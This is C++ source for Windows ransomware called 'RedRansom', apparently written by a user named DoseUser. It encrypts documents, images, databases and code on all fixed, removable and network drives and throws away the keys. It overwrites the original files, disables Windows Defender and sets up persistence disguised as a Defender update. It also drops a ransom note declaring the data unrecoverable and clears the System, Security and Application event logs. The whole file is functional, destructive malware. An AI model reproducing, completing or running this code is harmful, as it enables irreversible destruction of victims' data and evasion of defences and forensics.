//  CODe0Ransomware
//Ransomware por DoseUser
// 7/06/2026

#include <windows.h>
#include <wincrypt.h>
#include <string>
#include <vector>
#include <fstream>
#include <iostream>
#include <thread>
#include <mutex>
#include <queue>
#include <atomic>
#include <random>
#include <chrono>
#include <filesystem>
#include <algorithm>   
#include <cstring>     

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")

namespace fs = std::filesystem;

class RedRansom {
private:
    HCRYPTPROV hProv;
    std::mutex fileMutex;
    std::queue<std::wstring> fileQueue;
    std::atomic<bool> running{true};
    std::atomic<size_t> processedCount{0};
    
    const std::vector<std::wstring> targetExtensions = {
        L".txt", L".doc", L".docx", L".xls", L".xlsx", L".ppt", L".pptx",
        L".pdf", L".jpg", L".jpeg", L".png", L".gif", L".bmp", L".mp3",
        L".mp4", L".avi", L".mov", L".zip", L".rar", L".7z", L".sql",
        L".db", L".sqlite", L".mdb", L".accdb", L".pst", L".ost",
        L".php", L".asp", L".aspx", L".html", L".htm", L".xml", L".json",
        L".cpp", L".c", L".h", L".cs", L".java", L".py", L".js", L".ps1",
        L".bat", L".cmd", L".vbs", L".wsf", L".reg", L".ini", L".conf",
        L".config", L".log", L".bak", L".tmp", L".temp", L".iso", L".img"
    };
    
    const std::vector<std::wstring> skipPaths = {
        L"\\Windows\\", L"\\Program Files\\", L"\\Program Files (x86)\\",
        L"\\$Recycle.Bin\\", L"\\ProgramData\\Microsoft\\",
        L"\\boot\\", L"\\System Volume Information\\", L"\\WinSxS\\",
        L"\\Installer\\", L"\\SysWOW64\\", L"\\System32\\"
    };

    static constexpr size_t BUFFER_SIZE = 1024 * 1024; // 1MB buffer
    static constexpr size_t OVERWRITE_PASSES = 3;

public:
    RedRansom() {
        if (!CryptAcquireContext(&hProv, NULL, MS_ENH_RSA_AES_PROV, 
                                 PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
            CryptAcquireContext(&hProv, NULL, MS_ENH_RSA_AES_PROV,
                              PROV_RSA_AES, CRYPT_VERIFYCONTEXT | CRYPT_NEWKEYSET);
        }
    }
    
    ~RedRansom() {
        if (hProv) CryptReleaseContext(hProv, 0);
    }

    bool ShouldEncrypt(const std::wstring& path) {
        std::wstring ext = fs::path(path).extension().wstring();
        std::transform(ext.begin(), ext.end(), ext.begin(), ::towlower);
        for (const auto& target : targetExtensions) {
            if (ext == target) return true;
        }
        return false;
    }
    
    bool ShouldSkip(const std::wstring& path) {
        std::wstring lowerPath = path;
        std::transform(lowerPath.begin(), lowerPath.end(), lowerPath.begin(), ::towlower);
        for (const auto& skip : skipPaths) {
            if (lowerPath.find(skip) != std::wstring::npos)
                return true;
        }
        return false;
    }

    void SecureOverwrite(const std::wstring& filepath) {
        HANDLE hFile = CreateFileW(filepath.c_str(), GENERIC_WRITE | GENERIC_READ, 
                                   0, NULL, OPEN_EXISTING, 
                                   FILE_FLAG_WRITE_THROUGH | FILE_FLAG_NO_BUFFERING, NULL);
        
        if (hFile == INVALID_HANDLE_VALUE) {
            hFile = CreateFileW(filepath.c_str(), GENERIC_WRITE, 0, NULL,
                               OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, NULL);
            if (hFile == INVALID_HANDLE_VALUE) return;
        }

        LARGE_INTEGER fileSize;
        if (!GetFileSizeEx(hFile, &fileSize)) {
            CloseHandle(hFile);
            return;
        }

        std::vector<BYTE> buffer(BUFFER_SIZE);
        DWORD bytesWritten;
        LARGE_INTEGER pos = {0};

        for (int pass = 0; pass < OVERWRITE_PASSES; ++pass) {
            BYTE pattern = (pass == 0) ? 0x00 : (pass == 1) ? 0xFF : 0;
            
            pos.QuadPart = 0;
            SetFilePointerEx(hFile, pos, NULL, FILE_BEGIN);
            
            LONGLONG remaining = fileSize.QuadPart;
            while (remaining > 0) {
                DWORD toWrite = (remaining > (LONGLONG)BUFFER_SIZE) ? BUFFER_SIZE : (DWORD)remaining;
                
                if (pass == 2) {
                    CryptGenRandom(hProv, toWrite, buffer.data());
                } else {
                    memset(buffer.data(), pattern, toWrite);
                }
                
                if (!WriteFile(hFile, buffer.data(), toWrite, &bytesWritten, NULL))
                    break;
                
                remaining -= bytesWritten;
            }
            FlushFileBuffers(hFile);
        }

        SetFilePointerEx(hFile, {0}, NULL, FILE_BEGIN);
        SetEndOfFile(hFile);
        CloseHandle(hFile);
        
        WCHAR tempPath[MAX_PATH];
        WCHAR tempName[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        GetTempFileNameW(tempPath, L"DEL", 0, tempName);
        MoveFileExW(filepath.c_str(), tempName, MOVEFILE_REPLACE_EXISTING);
        DeleteFileW(tempName);
    }

    void EncryptFileAES(const std::wstring& filepath) {
        try {
            HANDLE hTest = CreateFileW(filepath.c_str(), GENERIC_READ | GENERIC_WRITE, 
                                      0, NULL, OPEN_EXISTING, 0, NULL);
            if (hTest == INVALID_HANDLE_VALUE) return;
            CloseHandle(hTest);

            LARGE_INTEGER fileSize;
            HANDLE hFile = CreateFileW(filepath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                      NULL, OPEN_EXISTING, 0, NULL);
            if (hFile == INVALID_HANDLE_VALUE) return;
            GetFileSizeEx(hFile, &fileSize);
            CloseHandle(hFile);

            if (fileSize.QuadPart == 0) return;

            std::wstring tempPath = filepath + L".tmpenc";
            
            BYTE sessionKey[32];
            BYTE iv[16];
            CryptGenRandom(hProv, 32, sessionKey);
            CryptGenRandom(hProv, 16, iv);

            HCRYPTHASH hHash;
            HCRYPTKEY hSessionKey;
            CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash);
            CryptHashData(hHash, sessionKey, 32, 0);
            CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hSessionKey);
            CryptSetKeyParam(hSessionKey, KP_IV, iv, 0);

            // Usar .c_str() aquí
            std::ofstream outFile(tempPath.c_str(), std::ios::binary);
            outFile.write(reinterpret_cast<char*>(iv), 16);
            outFile.write(reinterpret_cast<char*>(&fileSize.QuadPart), 8);

            std::ifstream inFile(filepath.c_str(), std::ios::binary);
            std::vector<BYTE> buffer(BUFFER_SIZE);
            std::vector<BYTE> encrypted(BUFFER_SIZE + 16);
            
            BOOL final = FALSE;
            while (!inFile.eof()) {
                inFile.read(reinterpret_cast<char*>(buffer.data()), BUFFER_SIZE);
                std::streamsize bytesRead = inFile.gcount();
                if (inFile.eof()) final = TRUE;
                
                DWORD len = (DWORD)bytesRead;
                DWORD bufLen = len + 16;
                memcpy(encrypted.data(), buffer.data(), len);
                CryptEncrypt(hSessionKey, 0, final, 0, encrypted.data(), &len, bufLen);
                outFile.write(reinterpret_cast<char*>(encrypted.data()), len);
            }

            inFile.close();
            outFile.close();
            
            CryptDestroyKey(hSessionKey);
            CryptDestroyHash(hHash);
            SecureZeroMemory(sessionKey, 32);

            SecureOverwrite(filepath);
            
            std::wstring newName = filepath + L".red";
            MoveFileExW(tempPath.c_str(), newName.c_str(), MOVEFILE_REPLACE_EXISTING);
            processedCount++;
        } catch (const std::exception&) {}
    }

    void CollectFiles(const std::wstring& path, std::vector<std::wstring>& files) {
        try {
            for (const auto& entry : fs::directory_iterator(path, 
                 fs::directory_options::skip_permission_denied)) {
                if (!running) return;
                try {
                    if (ShouldSkip(entry.path().wstring()))
                        continue;
                    if (entry.is_directory() && !entry.is_symlink()) {
                        CollectFiles(entry.path().wstring(), files);
                    } else if (entry.is_regular_file() && 
                              ShouldEncrypt(entry.path().wstring())) {
                        files.push_back(entry.path().wstring());
                    }
                } catch (...) { continue; }
            }
        } catch (...) {}
    }

    void ProcessWorker() {
        while (running) {
            std::wstring file;
            {
                std::lock_guard<std::mutex> lock(fileMutex);
                if (fileQueue.empty()) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(100));
                    continue;
                }
                file = fileQueue.front();
                fileQueue.pop();
            }
            if (!file.empty()) EncryptFileAES(file);
        }
    }

    void EncryptDirectory(const std::wstring& path) {
        std::vector<std::wstring> files;
        CollectFiles(path, files);
        {
            std::lock_guard<std::mutex> lock(fileMutex);
            for (const auto& f : files) fileQueue.push(f);
        }
    }

    void EncryptAllDrives() {
        wchar_t drives[256];
        DWORD len = GetLogicalDriveStringsW(256, drives);
        
        std::vector<std::wstring> targetDrives;
        wchar_t* drive = drives;
        while (*drive) {
            UINT type = GetDriveTypeW(drive);
            if (type == DRIVE_FIXED || type == DRIVE_REMOTE || type == DRIVE_REMOVABLE) {
                targetDrives.push_back(drive);
            }
            drive += wcslen(drive) + 1;
        }

        std::vector<std::thread> workers;
        unsigned int threads = std::thread::hardware_concurrency();
        if (threads == 0) threads = 4;
        
        for (unsigned int i = 0; i < threads; ++i) {
            workers.emplace_back(&RedRansom::ProcessWorker, this);
        }

        for (const auto& d : targetDrives) {
            EncryptDirectory(d);
        }

        while (running) {
            {
                std::lock_guard<std::mutex> lock(fileMutex);
                if (fileQueue.empty()) {
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    if (fileQueue.empty()) break;
                }
            }
            std::this_thread::sleep_for(std::chrono::milliseconds(500));
        }

        running = false;
        for (auto& t : workers) if (t.joinable()) t.join();
    }

    void DisableDefender() {
        HKEY hKey;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, 
            L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
            0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
            DWORD value = 1;
            RegSetValueExW(hKey, L"DisableRealtimeMonitoring", 0, REG_DWORD, 
                          reinterpret_cast<const BYTE*>(&value), sizeof(value));
            RegCloseKey(hKey);
        }
        system("powershell -Command \"Set-MpPreference -DisableRealtimeMonitoring $true\" 2>nul >nul");
        system("powershell -Command \"Set-MpPreference -DisableBehaviorMonitoring $true\" 2>nul >nul");
    }

    void AddPersistence() {
        WCHAR path[MAX_PATH];
        GetModuleFileNameW(NULL, path, MAX_PATH);
        
        HKEY hKey;
        if (RegOpenKeyExW(HKEY_CURRENT_USER, 
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExW(hKey, L"WindowsDefenderUpdate", 0, REG_SZ, 
                          reinterpret_cast<const BYTE*>(path), 
                          (wcslen(path) + 1) * sizeof(wchar_t));
            RegCloseKey(hKey);
        }

        WCHAR destPath[MAX_PATH];
        GetEnvironmentVariableW(L"APPDATA", destPath, MAX_PATH);
        wcscat_s(destPath, MAX_PATH, L"\\Microsoft\\Windows\\winupdate.exe");
        
        CreateDirectoryW((std::wstring(destPath).substr(0, 
            wcslen(destPath) - 12)).c_str(), NULL);
        CopyFileW(path, destPath, FALSE);
        
        PROCESS_INFORMATION pi;
        STARTUPINFOW si = {sizeof(si)};
        CreateProcessW(destPath, NULL, NULL, NULL, FALSE, 
                      CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    }

    void DropNote() {
        const char* note = 
            "=================================================================\n"
            "                    RED TEAM OPERATION\n"
            "=================================================================\n\n"
            "This system has been encrypted\n"
            "SYSTEM DESTROYED\n"
            "Encryption Algorithm: AES-256-CBC\n"
            "Status: IRREVERSIBLE - No recovery key exists\n\n"
            "Contact: doseuser - discord\n"
            "Date: NO MORE\n"
            "=================================================================\n";
        
        std::vector<std::wstring> locations = {
            L"C:\\README_RED.txt",
            L"C:\\Users\\Public\\README_RED.txt",
            L"C:\\Windows\\Temp\\README_RED.txt"
        };

        for (const auto& loc : locations) {
            std::ofstream noteFile(loc.c_str());  // ← .c_str() agregado
            if (noteFile) {
                noteFile << note;
                noteFile.close();
            }
        }
    }

    void Execute() {
        BOOL isAdmin = FALSE;
        PSID administratorsGroup = NULL;
        SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
        
        if (AllocateAndInitializeSid(&NtAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID,
            DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &administratorsGroup)) {
            CheckTokenMembership(NULL, administratorsGroup, &isAdmin);
            FreeSid(administratorsGroup);
        }

        if (isAdmin) DisableDefender();
        AddPersistence();
        EncryptAllDrives();
        DropNote();
        if (isAdmin) {
            system("wevtutil cl System 2>nul");
            system("wevtutil cl Security 2>nul");
            system("wevtutil cl Application 2>nul");
        }
    }
};

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, 
                    LPWSTR lpCmdLine, int nCmdShow) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    RedRansom ransom;
    ransom.Execute();
    return 0;
}
